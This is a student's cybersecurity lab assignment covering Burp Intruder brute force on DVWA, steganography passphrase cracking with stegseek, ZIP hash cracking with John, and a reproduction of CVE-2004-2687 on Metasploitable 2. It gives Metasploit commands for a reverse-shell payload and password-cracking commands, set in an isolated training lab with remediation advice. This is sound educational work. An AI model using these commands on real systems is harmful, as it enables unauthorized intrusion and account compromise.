**ASSIGNMENT: 07**

**TRAINED BY: MR. WASEEM ABBAS KHAN**

**SUBMITTED BY: MEHAK ZAHRA**

**COHORT: PSEB-CYBER-ISB-02**

**DEADLINE: 21<sup>st</sup> NOVEMBER, 2026**

**TASK: 2 (Brute-Force and Cracking)**

1.  Run the Intruder attack on DVWA Low, Medium and High. Record the
    time at each level. In one paragraph, explain why Medium does not
    stop the attack. ***(Brute Force)***

- First, we write the credentials, username = admin, password = admin as
  a test login.

<img src="./media/image1.png" style="width:6.5in;height:2.93819in" />

- Those credentials are incorrect.

<img src="./media/image2.png" style="width:6.5in;height:2.76042in" />

**<u>SECURITY LEVEL = LOW</u>**

- Now open burp and its browser and intercept the request by giving same
  credentials.

<img src="./media/image3.png" style="width:6.5in;height:2.87708in" />

- Send the request to intruder and set the attack to “Sniper attack”.

<img src="./media/image4.png" style="width:6.5in;height:2.8875in" />

- Add a payload in value of password. Then load the wordlist of
  passwords and add a grep match “login incorrect”, same as shown in the
  browser when the login was incorrect. Then click on “Start attack”.

<img src="./media/image5.png" style="width:6.5in;height:2.86667in" />

- The attack is done and a successful password has been found which is
  in the “3” number request i.e. “password”.

- The correct password will have length differ than all others and also,
  we can see that we added a grep match of “password incorrect” which is
  not 1 in this request. Hence, it is the right password.

- **<u>Time Record</u>**: As shown in the image below, at the Low
  Security Level, the brute-force attack completed in less than a
  minute. The wordlist contained 260+ entries, and the attack tested all
  these entries and found the correct password within this short time.
  There was only a difference of a few milliseconds between the
  requests.

<img src="./media/image6.png" style="width:6.5in;height:2.87014in" />

- After forwarding it, the login is successful.

<img src="./media/image7.png" style="width:6.5in;height:2.85694in" />

**<u>SECURITY LEVEL = MEDIUM</u>**

- Now change the security level to medium and repeat the same steps as
  done for low security level and observe the time record.

<!-- -->

- **<u>Time Record</u>**: As shown in the image below, at the Medium
  security level, the brute-force attack took more than one minute to
  complete. The wordlist contained 260+ entries and the attack tested
  all entries. The requests took longer compared to the Low security
  level.

<img src="./media/image8.png" style="width:6.5in;height:2.86181in" />

**<u>SECURITY LEVEL = HIGH</u>**

- Now change the security level to high and repeat the same steps as
  done for low and medium security levels and observe the time record.

<!-- -->

- **<u>Time Record</u>**: As shown in the image below, at the High
  security level, the brute-force attack took more than five minutes to
  complete. The wordlist contained 50+ entries and the attack tested all
  entries. The requests took longer compared to the Low and Medium
  security level.

<img src="./media/image9.png" style="width:6.5in;height:2.88056in" />

- At the Medium security level, the brute-force attack took more time
  because a delay was introduced between login attempts. However, it did
  not completely stop the attack because it only slowed down the
  password-guessing process. The attacker could still try multiple
  passwords and eventually find the correct password.

------------------------------------------------------------------------

2.  Hide a secret in a JPEG with a passphrase. Then show the recovery:
    detect the hidden data, crack the passphrase, extract the content.
    Note each step. ***(Steganography)***

- To hide a secret in a .jpeg with a passphrase, we first make a file
  and write any message inside it.

- Then run,

  <u>cmd</u>: “ steghide embed -cf image.jpeg -ef file.txt ”\
  In this case the “image.jpeg” is named as “sunset.jpeg” and “file.txt”
  is named as “new.txt”.

- Then make your passphrase and re-enmter it.

- The text of the file will be embedded into image.

<img src="./media/image10.png" style="width:6.5in;height:0.94861in" />

- Now check the actual file type, format and its metadata to ensure
  image is suitable for steghide.

- For this purpose, we used 2 commands.

- The file command tells us about the actual format of the file/image.

- The exiftool tells us about the metadata of the file/image.

<img src="./media/image11.png" style="width:6.5in;height:2.27708in" />

**The Recovery Phase**

- Now for detecting the hidden data, we used :

- <u>cmd</u>: “ steghide info sunset.jpeg ”

- which shows information about embedded file.

<img src="./media/image12.png" style="width:6.5in;height:1.37222in" />

- For cracking the passphrase, we use

- cmd: “ stegseek sunset.jpeg wordlist ”

- If the passphrase, you used to embed file, is present in the wordlist
  you selected, then it will be cracked. In this case, the passphrase
  was present in wordlist so it’s cracked.

<img src="./media/image13.png" style="width:6.5in;height:1.06042in" />

- Now read the text inside the cracked file to check if it’s correct or
  not.

- Hence, in this case, it is correct.

<img src="./media/image14.png" style="width:6.5in;height:0.60347in" />

------------------------------------------------------------------------

3.  Make a password-protected ZIP, extract the hash, crack it, and
    explain what the hash format says about the protection strength.
    ***(Archive Cracking)***

- <u>cmd</u>: “ zip –password (your password here) file.zip file.txt ”

- In this case, the passord is “mypassword” and the zip file being
  namesd as protected.zip and the file he file that needs to be
  password-protected in the ZIP archive is named as “task.txt”.

- Then, unzip the file with the password you used while creating it.

- In order to not delete, remove or overwrite the original file, press
  “n”.

<img src="./media/image15.png" style="width:6.5in;height:1.17292in" />

- Now to extract the hash of the contents of the file, use “zip2john”
  and save it in “hash.txt”.

<img src="./media/image16.png" style="width:6.5in;height:0.64167in" />

- For cracking, we use the wordlist. If the wordlist contains the
  password, you set for protecting the file, then it will crack. In this
  case, it’s cracked.

- As, we cracked only one password till now, so the “--show” option
  shows that 1 password has cracked.

<img src="./media/image17.png" style="width:6.5in;height:1.38264in" />

**Hash Format and Protection Strength:**

The extracted hash uses the PKZIP format, identified by the \$pkzip\$
and \$/pkzip\$ markers. It contains the information required by
password-cracking tools to test password guesses against the protected
ZIP archive.

The password used for this task was simple, making it easier to recover
through a dictionary attack. This demonstrates that password-protected
ZIP files can be vulnerable when weak passwords are used. The exact
encryption strength cannot be determined from the PKZIP identifier
alone.

------------------------------------------------------------------------

4.  Pick one CVE with a public proof of concept. Build a dual-adapter
    lab, reproduce it, and write a two-page report with a remediation
    section. ***(CVE Reproduction)***

**CVE-2004-2687: DistCC Daemon Remote Command Execution**

*Vulnerability Reproduction and Remediation Report*

1.  **Objective**

    The objective of this lab is to select a publicly known CVE with an
    available proof-of-concept (PoC) exploit, create an isolated virtual
    lab, test the vulnerability on a vulnerable machine, and document
    the results along with possible solutions. The selected
    vulnerability for this lab is CVE-2004-2687, which affects the
    DistCC distributed compilation service.

2.  **Vulnerability Overview**

    DistCC is a tool that allows computers to share compilation tasks
    over a network. The vulnerability affects DistCC services running on
    port 3632/TCP when access is not properly restricted. It allows an
    attacker to send compilation jobs without authentication. The
    service executes these jobs without checking whether the sender is
    allowed to do so. As a result, an attacker can run commands remotely
    on the target machine with the same privileges as the distccd
    process.

- **CVE ID:** CVE-2004-2687

- **Affected Service:** distccd (DistCC Daemon), default port 3632/TCP

- **Vulnerability Type:** Unauthenticated Remote Command Execution

- **CVSSv2 Score:** 9.3 (High)

3.  **Research and References**

    The vulnerability and its exploitation method were researched using
    the following reliable sources:

- **NVD / CVE.org:** Official vulnerability description: distccd does
  not enforce authentication and executes compilation jobs from any
  remote client. (https://nvd.nist.gov/vuln/detail/CVE-2004-2687)

- **Exploit-DB:** EDB-ID 9915 – Metasploit exploit module source code,
  authored by H D Moore. (https://www.exploit-db.com/exploits/9915)

- **Rapid7:** Documentation for the Metasploit module
  exploit/unix/misc/distcc_exec.
  (https://www.rapid7.com/db/modules/exploit/unix/misc/distcc_exec/)

- **GitHub:** Standalone Python proof-of-concept that manually builds
  the DistCC protocol request to achieve command execution.
  (https://gist.github.com/cxzero/045e0c097f34c48aefb097d7f8262b05)

4.  **Lab Environment and Network Layout**

    A dual-adapter virtual lab was created using two virtual machines:
    Kali Linux as the attacker machine and Metasploitable 2 as the
    target machine. The network was configured to keep the vulnerable
    target isolated from the host machine and the internet.

    **Network Layout:**

- **Kali Linux (Attacker):** Adapter 1 was set to NAT for internet
  access, while Adapter 2 was connected to an Internal Network with a
  static IP address.

> <img src="./media/image18.png" style="width:6.5in;height:0.425in" />

- **Metasploitable 2 (Target):** Only Adapter 1 was enabled and
  connected to the same Internal Network as Kali's second adapter. It
  was also assigned a static IP address.

> <img src="./media/image19.png" style="width:6.5in;height:0.35in" />

- No NAT, Bridged, or Host-Only adapter was enabled on the target
  machine. This keeps the target isolated from the host machine and
  external networks.

5.  **Isolation Confirmation**

    Before starting the exploitation, network isolation was checked from
    both sides:

- From Kali Linux, a ping was sent to the Metasploitable target using
  the internal network. The ping was successful, confirming that both
  virtual machines could communicate.

> <img src="./media/image20.png" style="width:6.5in;height:1.05764in" />

- From the physical host machine, a ping was sent to the target's
  internal IP address. The request timed out,
  confirming that the target could not be reached from the host machine.

> <img src="./media/image21.png" style="width:6.5in;height:3.23333in" />

This confirmed that the target was accessible only within the isolated
virtual network.

6.  **Exploitation steps**

    1.  **Reconnaissance**

    An Nmap scan was run against the target to confirm the DistCC
    service was running and exposed on its default port:

    nmap -sV -p 3632 192.168.50.20

    <img src="./media/image22.png" style="width:6.5in;height:1.09097in" />

    2.  **Exploitation**

    The Metasploit module exploit/unix/misc/distcc_exec was used.
    RHOSTS, LHOST and PAYLOAD (cmd/unix/reverse) were configured, then
    the exploit was run, resulting in successful command execution and
    shell access on the target.

    use exploit/unix/misc/distcc_exec

    set RHOSTS 192.168.50.20

    set LHOST 192.168.50.10

    set PAYLOAD cmd/unix/reverse

    run

    <img src="./media/image23.png" style="width:6.5in;height:1.62871in" />

    <img src="./media/image24.png" style="width:6.5in;height:1.97569in" />

    3.  **Post-Exploitation Verification**

    The compromise was confirmed via basic enumeration on the obtained
    shell:

    whoami

    id

    ls

    <img src="./media/image25.png" style="width:6.5in;height:1.77917in" />

7.  **Impact**

    If this vulnerability is successfully exploited, an attacker can run
    commands on the target machine without authentication. These
    commands run with the privileges of the distccd process. This may
    allow the attacker to gain control of the system, steal data, create
    backdoors, or use the compromised machine to attack other systems on
    the network.

8.  **Remediation**

- Do not expose the DistCC service to public or untrusted networks. If
  the service is needed, use the --allow option to allow access only
  from trusted IP addresses.

- Configure firewall rules to block incoming connections to port
  3632/TCP from untrusted systems. Also, disable the service when it is
  not needed.

- Keep build systems on a separate and isolated network. Monitor network
  traffic on port 3632 for any unusual activity.

9.  **Conclusion**

    In this lab, CVE-2004-2687 was successfully tested in an isolated
    virtual environment using Kali Linux and Metasploitable 2.

    Before exploitation, network isolation was checked by confirming
    that the target was reachable from Kali but not from the physical
    host machine.

    This lab helped demonstrate the risks of running network services
    without proper security and showed the importance of network
    isolation, access control and service security.

10. **References**

- NVD/CVE.org: nvd.nist.gov/vuln/detail/CVE-2004-2687

- Exploit-DB (EDB-ID 9915): exploit-db.com/exploits/9915

- Rapid7: rapid7.com/db/modules/exploit/unix/misc/distcc_exec

- GitHub PoC: gist.github.com/cxzero/045e0c097f34c48aefb097d7f8262b05

------------------------------------------------------------------------
